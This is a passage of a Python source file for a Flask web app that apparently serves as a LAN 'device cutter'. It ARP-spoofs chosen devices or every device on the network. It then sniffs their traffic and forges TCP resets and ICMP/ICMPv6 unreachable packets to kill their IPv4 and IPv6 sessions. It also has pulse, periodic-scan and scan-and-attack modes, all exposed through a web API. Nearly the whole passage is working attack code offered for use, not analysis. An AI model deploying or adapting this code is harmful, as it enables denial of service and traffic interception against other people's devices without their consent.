                    icmp = Ether(dst=mac, src=self.real_mac)/\
                           IP(src=self.gateway_ip or dst, dst=target_ip)/\
                           ICMP(type=3, code=3)/Raw(load=quote)
                    sendp(icmp, verbose=False)
            except Exception:
                pass

        try:
            sniff(filter="ip and (tcp or udp)", prn=handle, store=0, iface=self.interface)
        except Exception:
            pass

    def _session_killer_v6(self):
        """Tear down IPv6 TCP/UDP sessions of blocked devices."""
        def handle(pkt):
            try:
                if not pkt.haslayer(IPv6) or not pkt.haslayer(Ether):
                    return
                if not (pkt.haslayer(TCP) or pkt.haslayer(UDP)):
                    return
                eth = pkt[Ether]
                src_mac = eth.src.lower()
                dst_mac = eth.dst.lower()
                target_mac = None
                outbound = False
                if self._is_blocked_mac(src_mac, family="ipv6"):
                    target_mac = src_mac
                    outbound = True
                elif self._is_blocked_mac(dst_mac, family="ipv6"):
                    target_mac = dst_mac
                if not target_mac:
                    return
                src = pkt[IPv6].src
                dst = pkt[IPv6].dst

                if pkt.haslayer(TCP):
                    t = pkt[TCP]
                    flags = int(t.flags)
                    if flags & 0x04:
                        return
                    key = ("6", target_mac, src, dst, t.sport, t.dport)
                    if not self._should_send_reset(key, 0.5):
                        return
                    if outbound:
                        if flags & 0x02:
                            rst = Ether(dst=target_mac, src=self.real_mac)/\
                                  IPv6(src=dst, dst=src)/\
                                  TCP(sport=t.dport, dport=t.sport, flags="RA",
                                      seq=0, ack=t.seq + 1)
                        else:
                            seq = t.ack if (flags & 0x10) else 0
                            rst = Ether(dst=target_mac, src=self.real_mac)/\
                                  IPv6(src=dst, dst=src)/\
                                  TCP(sport=t.dport, dport=t.sport, flags="R", seq=seq)
                    else:
                        if flags & 0x02:
                            seq = t.seq + 1
                        else:
                            seq = t.seq + ((t.dataofs * 4) if t.dataofs else 20) + len(bytes(t.payload))
                        rst = Ether(dst=target_mac, src=self.real_mac)/\
                              IPv6(src=src, dst=dst)/\
                              TCP(sport=t.sport, dport=t.dport, flags="R", seq=seq)
                    sendp(rst, verbose=False)
                elif pkt.haslayer(UDP):
                    if not outbound:
                        return
                    u = pkt[UDP]
                    key = ("6", target_mac, src, dst, u.sport, u.dport)
                    if not self._should_send_reset(key, 0.3):
                        return
                    quote = bytes(pkt[IPv6])[:1232]
                    icmp = Ether(dst=target_mac, src=self.real_mac)/\
                           IPv6(src=dst, dst=src)/\
                           ICMPv6DestUnreach(code=4)/Raw(load=quote)
                    sendp(icmp, verbose=False)
            except Exception:
                pass

        try:
            sniff(filter="ip6 and (tcp or udp)", prn=handle, store=0, iface=self.interface)
        except Exception:
            pass

    def _ensure_attack(self, ip, mac, mode=None):
        if not ip or not mac or ip in (self.gateway_ip, self.local_ip):
            return False
        with self.lock:
            mode = mode or self.block_mode
            if mode not in ("ipv4", "ipv6", "both"):
                mode = "both"
            self.known_macs[ip] = mac
            info = self.active_targets.get(ip)
            if (info and info.get("running")
                    and str(info.get("mac", "")).lower() == mac.lower()
                    and info.get("mode", "both") == mode):
                thread = info.get("thread")
                if thread is not None and thread.is_alive():
                    return False
                thread = threading.Thread(target=self._spoof_loop, args=(ip, mac, mode), daemon=True)
                info["thread"] = thread
                info["running"] = True
                thread.start()
                return False
            info = {"mac": mac, "running": True, "mode": mode, "thread": None}
            self.active_targets[ip] = info
            thread = threading.Thread(target=self._spoof_loop, args=(ip, mac, mode), daemon=True)
            info["thread"] = thread
            thread.start()
        return True

    def toggle_attack(self, ip, mac, state, mode=None):
        if state:
            self._ensure_attack(ip, mac, mode)
        else:
            with self.lock:
                info = self.active_targets.pop(ip, None)
                if info:
                    info["running"] = False
                    mac = mac or info.get("mac")
            if mac:
                self._restore(ip, mac)

    def toggle_all(self, state, devices=None, mode=None):
        with self.lock:
            if mode in ("ipv4", "ipv6", "both"):
                self.block_mode = mode
            self.global_state = state
            use_mode = self.block_mode
        if state:
            if not devices:
                devices = self.scan()
            for dev in devices:
                ip, mac = dev.get("ip"), dev.get("mac")
                if ip and mac and ip not in (self.gateway_ip, self.local_ip):
                    self._ensure_attack(ip, mac, use_mode)
        else:
            with self.lock:
                targets = [(ip, info.get("mac")) for ip, info in self.active_targets.items()]
                for info in self.active_targets.values():
                    info["running"] = False
                self.active_targets.clear()
            for ip, mac in targets:
                if mac:
                    self._restore(ip, mac)

    def _restore(self, ip, mac):
        pkt_target = Ether(dst=mac, src=self.gateway_mac)/ARP(
            op=2, pdst=ip, hwdst=mac, psrc=self.gateway_ip, hwsrc=self.gateway_mac
        )
        pkt_gateway = Ether(dst=self.gateway_mac, src=mac)/ARP(
            op=2, pdst=self.gateway_ip, hwdst=self.gateway_mac, psrc=ip, hwsrc=mac
        )
        sendp(pkt_target, count=7, inter=0.01, verbose=False)
        sendp(pkt_gateway, count=7, inter=0.01, verbose=False)
        with self.lock:
            peers = [
                (pip, pmac) for pip, pmac in self.known_macs.items()
                if pip not in (ip, self.gateway_ip, self.local_ip)
                and pmac and pmac.lower() != mac.lower()
            ]
        for pip, pmac in peers:
            try:
                sendp(Ether(dst=mac, src=pmac)/ARP(
                    op=2, pdst=ip, hwdst=mac, psrc=pip, hwsrc=pmac
                ), count=2, verbose=False)
                sendp(Ether(dst=pmac, src=mac)/ARP(
                    op=2, pdst=pip, hwdst=pmac, psrc=ip, hwsrc=mac
                ), count=2, verbose=False)
            except Exception:
                pass
        if self.gateway_ipv6 and self.gateway_mac:
            try:
                na = Ether(dst=mac, src=self.gateway_mac)/\
                     IPv6(src=self.gateway_ipv6, dst="ff02::1")/\
                     ICMPv6ND_NA(tgt=self.gateway_ipv6, R=1, S=1, O=1)/\
                     ICMPv6NDOptDstLLAddr(lladdr=self.gateway_mac)
                ra = Ether(dst=mac, src=self.gateway_mac)/\
                     IPv6(src=self.gateway_ipv6, dst="ff02::1")/\
                     ICMPv6ND_RA(chlim=255, M=0, O=0, routerlifetime=1800)/\
                     ICMPv6NDOptSrcLLAddr(lladdr=self.gateway_mac)
                sendp(na, count=3, inter=0.01, verbose=False)
                sendp(ra, count=3, inter=0.01, verbose=False)
            except Exception:
                pass

    def stop_all(self):
        self.is_running = False
        with self.lock:
            self.global_state = False
            self.periodic_interval = None
            targets = [(ip, info.get("mac")) for ip, info in self.active_targets.items()]
            for info in self.active_targets.values():
                info["running"] = False
            self.active_targets.clear()
        for ip, mac in targets:
            if mac:
                self._restore(ip, mac)
        self._toggle_ip_forwarding(enable=True)

    def _reconcile_targets(self, devices):
        with self.lock:
            global_block = self.global_state
            default_mode = self.block_mode
            modes_by_mac = {
                str(info.get("mac", "")).lower(): info.get("mode", default_mode)
                for info in self.active_targets.values() if info.get("running")
            }
        by_mac = {dev.get("mac", "").lower(): dev for dev in devices if dev.get("mac")}
        for dev in devices:
            ip, mac = dev.get("ip"), dev.get("mac")
            if not ip or not mac or ip in (self.gateway_ip, self.local_ip):
                continue
            mac_l = mac.lower()
            if global_block:
                self._ensure_attack(ip, mac, default_mode)
            elif mac_l in modes_by_mac:
                self._ensure_attack(ip, mac, modes_by_mac[mac_l])

        with self.lock:
            tracked = [(ip, info.get("mac"), info.get("mode", default_mode))
                       for ip, info in self.active_targets.items()]
        for old_ip, mac, mode in tracked:
            if not mac:
                continue
            dev = by_mac.get(mac.lower())
            if dev and dev.get("ip") and dev["ip"] != old_ip:
                self.toggle_attack(old_ip, mac, False)
                self._ensure_attack(dev["ip"], mac, mode)

    def _periodic_scan_loop(self, interval):
        while self.is_running and self.periodic_interval is not None:
            time.sleep(interval)
            if not self.is_running or self.periodic_interval is None:
                break
            try:
                devices = self.scan()
                self._reconcile_targets(devices)
            except Exception:
                pass

    def start_periodic_scan(self, interval):
        """Start periodic network scanning at given interval (seconds)"""
        if self.periodic_thread is not None and self.periodic_thread.is_alive():
            return False, "Periodic scan already running"
        self.periodic_interval = interval
        self.periodic_thread = threading.Thread(target=self._periodic_scan_loop, args=(interval,), daemon=True)
        self.periodic_thread.start()
        return True, f"Periodic scan started: every {interval} seconds"

    def stop_periodic_scan(self):
        """Stop periodic scan and restore all targets"""
        self.periodic_interval = None
        if self.periodic_thread is not None:
            self.periodic_thread = None
        self.toggle_all(False, None)
        return True, "Periodic scan stopped, all targets restored"

    def set_pulse_duration(self, seconds):
        """Set pulse mode duration in seconds"""
        self.pulse_duration = seconds
        self.pulse_timer = None
        return True, f"Pulse mode set: {seconds} seconds"

    def pulse_attack(self):
        """Start pulse mode - cut all devices, auto-restore after duration"""
        if self.pulse_duration is None:
            return False, "Pulse duration not set. Use set_pulse_duration() first"
        with self.lock:
            self._pulse_token += 1
            token = self._pulse_token
        duration = self.pulse_duration
        self.toggle_all(True, None)

        def restore_after_pulse():
            time.sleep(duration)
            with self.lock:
                if token != self._pulse_token:
                    return
            self.toggle_all(False, None)
            self.pulse_duration = None
            self.pulse_timer = None

        self.pulse_timer = threading.Thread(target=restore_after_pulse, daemon=True)
        self.pulse_timer.start()
        return True, f"Pulse mode active: will restore in {duration} seconds"

    def scan_and_attack(self):
        """Scan network and auto-attack any new devices not already being tracked"""
        devices = self.scan()
        newly_attacked = 0
        for dev in devices:
            ip, mac = dev.get("ip"), dev.get("mac")
            if not ip or not mac or ip in (self.gateway_ip, self.local_ip):
                continue
            with self.lock:
                info = self.active_targets.get(ip)
                default_mode = self.block_mode
            if info is None:
                self._ensure_attack(ip, mac, default_mode)
                newly_attacked += 1
            elif str(info.get("mac", "")).lower() != mac.lower():
                mode = info.get("mode", default_mode)
                self.toggle_attack(ip, info.get("mac"), False)
                self._ensure_attack(ip, mac, mode)
                newly_attacked += 1
            else:
                self._ensure_attack(ip, mac, info.get("mode", default_mode))
        self._reconcile_targets(devices)
        return True, f"Scanned {len(devices)} devices, attacked {newly_attacked} new ones"

@app.route('/api/mode', methods=['POST'])
def set_mode():
    data = request.json or {}
    success, message = manager.set_block_mode(data.get('mode', 'both'))
    return jsonify({"status": "success" if success else "error", "message": message})

@app.route('/api/set_periodic', methods=['POST'])
def set_periodic():
    data = request.json
    interval = data.get('interval', 0)
    success, message = manager.start_periodic_scan(interval) if interval > 0 else (False, "Invalid interval")
    return jsonify({"status": "success" if success else "error", "message": message})

@app.route('/api/stop_periodic', methods=['POST'])
def stop_periodic_scan_api():
    success, message = manager.stop_periodic_scan()
    return jsonify({"status": "success" if success else "error", "message": message})

@app.route('/api/set_pulse', methods=['POST'])
def set_pulse():
    data = request.json
    seconds = data.get('duration', 0)
    success, message = manager.set_pulse_duration(seconds) if seconds > 0 else (False, "Invalid duration")
    return jsonify({"status": "success" if success else "error", "message": message})

@app.route('/api/pulse', methods=['POST'])
def pulse_attack_api():
    success, message = manager.pulse_attack()
    return jsonify({"status": "success" if success else "error", "message": message})

@app.route('/api/scan_and_attack', methods=['POST'])
def scan_and_attack_api():
    success, message = manager.scan_and_attack()
    return jsonify({"status": "success" if success else "error", "message": message})

manager = ArpManager()

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/api/scan')
def api_scan():
    try:
        devices = manager.scan()
        return jsonify({
            "status": "success", "devices": devices,
            "gateway": manager.gateway_ip, "mode": manager.block_mode
        })
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route('/api/toggle', methods=['POST'])
def api_toggle():
    data = request.json
    manager.toggle_attack(data['ip'], data['mac'], data['state'], data.get('mode'))
    return jsonify({"status": "success"})

@app.route('/api/toggle_all', methods=['POST'])
def api_toggle_all():
    data = request.json
    manager.toggle_all(data['state'], data.get('devices'), data.get('mode'))
    return jsonify({"status": "success"})

@app.route('/api/nickname', methods=['POST'])
def set_nickname():
    data = request.json # {mac, name, icon}
    db = load_db()
    db["devices"][data['mac']] = {"name": data['name'], "icon": data['icon']}
    save_db(db)
    return jsonify({"status": "success"})

@app.route('/api/status')
def api_status():
    with manager.bw_lock:
        ips = list(manager.bandwidth_stats.keys())
    stats = {ip: manager.get_bandwidth(ip) for ip in ips}
    with manager.lock:
        blocked = list(manager.active_targets.keys())
        target_modes = {ip: info.get("mode", manager.block_mode)
                        for ip, info in manager.active_targets.items()}
        global_state = manager.global_state
        block_mode = manager.block_mode
    return jsonify({
        "status": "success", "bandwidth": stats,
        "blocked": blocked, "target_modes": target_modes,
        "global_state": global_state, "mode": block_mode
    })

if __name__ == '__main__':
    if os.getuid() != 0:
        print("[!] Must run as root (sudo)")
        sys.exit(1)
    
    def signal_handler(sig, frame):
        print("\nShutting down and restoring network...")
        manager.stop_all()
        sys.exit(0)

    signal.signal(signal.SIGINT, signal_handler)
    app.run(host='0.0.0.0', port=5000, debug=False)
